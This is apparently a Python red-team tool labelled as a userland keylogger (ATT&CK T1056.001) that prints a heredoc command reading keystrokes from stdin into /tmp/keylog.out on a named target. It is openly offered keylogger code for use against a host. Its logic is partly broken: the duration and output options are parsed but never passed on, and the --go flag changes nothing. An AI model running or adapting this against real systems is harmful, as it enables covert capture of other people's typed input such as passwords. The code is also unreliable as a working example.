#!/usr/bin/env python3
"""Userland keylogger (T1056 / T1056.001 Input Capture).

Prints the capture command. Pass --go to mark it as ready to run. Stdlib only;
the printed command is a template the operator runs manually.
"""

from __future__ import annotations

import argparse
import json
from typing import Any

TOOL = "keylog"
TECHNIQUE = "T1056.001"
TACTIC = "Collection"


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="keylog.py",
        description="Userland keylogger (dry-run by default; prints command)",
    )
    p.add_argument("--target", required=True, help="target host")
    p.add_argument(
        "--duration",
        type=int,
        default=300,
        help="capture duration in seconds",
    )
    p.add_argument(
        "--output",
        default="/tmp/keylog.out",
        help="capture output path",
    )
    p.add_argument(
        "--go",
        action="store_true",
        help="mark as ready to execute",
    )
    p.add_argument("--json", action="store_true", help="emit JSON instead of the raw command")
    return p.parse_args(argv)


def command_for(target: str, duration: int = 300, output: str = "/tmp/keylog.out") -> str:
    return (
        f"python3 - <<'PY'\n"
        f"import tty, sys, time\n"
        f"end = time.time() + {duration}\n"
        f"with open('{output}', 'a') as f:\n"
        f"    while time.time() < end:\n"
        f"        ch = sys.stdin.read(1)\n"
        f"        if not ch: break\n"
        f"        f.write(repr(ch)); f.flush()\n"
        f"PY  # run against {target}"
    )


def execute(target: str, go: bool) -> dict[str, Any]:
    result: dict[str, Any] = {
        "tool": TOOL,
        "target": target,
        "go": go,
        "command": command_for(target),
        "technique": TECHNIQUE,
        "tactic": TACTIC,
    }
    if not go:
        result["note"] = "dry-run: command printed, not executed"
        return result
    return result


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    result = execute(args.target, args.go)
    if args.json:
        print(json.dumps(result, indent=2))
    else:
        print(result["command"])
        if not args.go:
            print("# dry-run: pass --go to execute")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
